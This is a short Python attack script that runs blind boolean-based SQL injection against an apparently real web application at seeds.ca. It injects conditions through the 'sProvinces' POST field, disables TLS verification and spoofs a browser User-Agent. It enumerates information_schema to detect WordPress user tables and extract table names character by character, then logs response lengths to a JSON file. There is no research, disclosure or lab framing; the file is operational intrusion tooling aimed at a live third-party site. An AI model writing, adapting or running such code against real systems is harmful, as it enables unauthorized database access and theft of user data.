import json,sys,requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "Q"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"application/json,*/*"})
B="https://seeds.ca/app/q/index.php"
def log(*a): print(*a,flush=True)
def call(cond):
    v="ON') OR ("+cond
    try: r=S.post(B,data={"qcmd":"srcSources","qfmt":"json","sProvinces":v},timeout=40,verify=False)
    except Exception as e: return {"err":str(e)[:90]}
    return {"s":r.status_code,"len":len(r.text)}
def nm(c): return "(SELECT SUBSTR(table_name FROM 1 FOR 1) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%\\_config' LIMIT 1)='%s"%c
T={"Q":[("wpseeds1","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name='wp_users')>0 AND '1"),
     ("wpschema_seeds","(SELECT table_schema FROM information_schema.tables WHERE table_name='wp_users' LIMIT 1)='seeds"),
     ("wpschema_seeds2","(SELECT table_schema FROM information_schema.tables WHERE table_name='wp_users' LIMIT 1)='seeds2"),
     ("users_tbl","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name='users')>0 AND '1"),
     ("c1_s",nm('s')),("c1_w",nm('w')),("c1_c",nm('c')),("c1_m",nm('m')),("c1_d",nm('d')),("c1_t",nm('t'))]}
out={"slice":sl,"res":{}}
for tag,cond in T[sl]:
    rec=call(cond); out["res"][tag]={"cond":cond,**rec}; log("REQ",tag,"len",rec.get("len"),rec.get("s"),rec.get("err",""))
json.dump(out,open("seeds13_out_%s.json"%sl,"w"),indent=1); log("DONE")
